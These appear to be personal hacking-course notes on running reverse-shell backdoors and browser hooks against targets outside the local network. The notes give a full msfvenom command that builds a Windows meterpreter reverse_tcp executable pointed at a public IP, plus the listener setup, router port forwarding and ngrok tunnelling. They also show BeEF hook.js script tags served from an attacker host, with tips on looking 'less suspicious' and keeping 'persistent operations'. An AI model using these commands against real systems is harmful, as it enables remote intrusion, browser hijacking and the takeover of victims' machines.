# Using The Above Attacks Outside The Local Network

## Overview of the Setup

Everything up to this point assumed the attacker and target are on the same local network. In reality, the target is usually somewhere else on the internet.

The challenge: reverse shells and backdoors connect back to `LHOST`. If that's a local IP (192.168.x.x), it only works on the local network. To work from anywhere, `LHOST` must be a publicly reachable IP.

Solutions:
1. **Port forwarding** on the home router — forward incoming connections to Kali
2. **Cloud VPS** — run the listener on a cloud server with a public IP (preferred)
3. **ngrok** — free tunneling service, no router config needed

---

## Ex1 - Generating a Backdoor That Works Outside the Network

### Get the public IP

```bash
curl ifconfig.me
# Returns the public IP of my internet connection
```

### Generate the backdoor with the public IP

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp \
         LHOST=MY_PUBLIC_IP \
         LPORT=4444 \
         -f exe \
         -o external_backdoor.exe
```

The listener must also be reachable at that IP:

```bash
msfconsole
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 0.0.0.0    # listen on all interfaces
set LPORT 4444
run
```

`LHOST 0.0.0.0` means accept connections on any interface — the public connection arrives at the router, gets forwarded to Kali, and Kali catches it on `0.0.0.0`.

---

## Configuring The Router To Forward Connections To Kali

### What port forwarding does

My public IP belongs to the router. The router uses NAT to share it with all devices on the local network. Without port forwarding, the router doesn't know which internal machine should receive incoming connections on port 4444.

Port forwarding tells the router: "connections arriving on port 4444 → send to Kali's local IP".

### Setting it up

```
1. Log into the router admin panel
   Usually: 192.168.1.1 or 192.168.0.1

2. Find the Port Forwarding section
   (sometimes under NAT, Virtual Server, or Advanced)

3. Add a rule:
   External port:  4444
   Internal IP:    Kali's local IP (find with: ip a)
   Internal port:  4444
   Protocol:       TCP

4. Save
```

### Find Kali's local IP

```bash
ip a | grep "inet "
# Look for 192.168.x.x or 10.x.x.x — that's the local IP to forward to
```

### Test it

From an external network (phone on mobile data):

```bash
nc PUBLIC_IP 4444
# If the connection reaches Kali's netcat listener, forwarding works
```

### Limitations

- **CGNAT**: Some ISPs assign "public" IPs that are actually behind the carrier's own NAT. Port forwarding won't work. Use a VPS instead.
- **Dynamic IP**: Home IPs change. Use a dynamic DNS service (`duckdns.org`, `no-ip.com`) or just use a VPS.

---

## Ex2 - Using BeEF Outside the Network

BeEF's hook script needs to point to a publicly reachable address — same problem as the backdoor.

### Option 1 — Port forward BeEF's port

```
Forward TCP 3000 → Kali's local IP:3000
```

In the hook injection, use the public IP:

```html
<script src="http://MY_PUBLIC_IP:3000/hook.js"></script>
```

### Option 2 — ngrok tunnel (no router config)

```bash
ngrok http 3000
# Gives a public URL like: https://abc123.ngrok.io
```

Update BeEF's config to use the ngrok URL:

```yaml
# /etc/beef-xss/config.yaml
http:
  host: "abc123.ngrok.io"
  port: 443
```

Hook script:

```html
<script src="https://abc123.ngrok.io/hook.js"></script>
```

The ngrok URL is HTTPS and looks less suspicious than a raw IP.

### Option 3 — VPS (best for persistent operations)

Run BeEF on the cloud VPS with a proper domain and Let's Encrypt cert. The hook is served from `https://my-domain.com/hook.js`. No port forwarding. No ngrok timeout. Always on.

---


_@kayShahbaaz (kayn0x)_
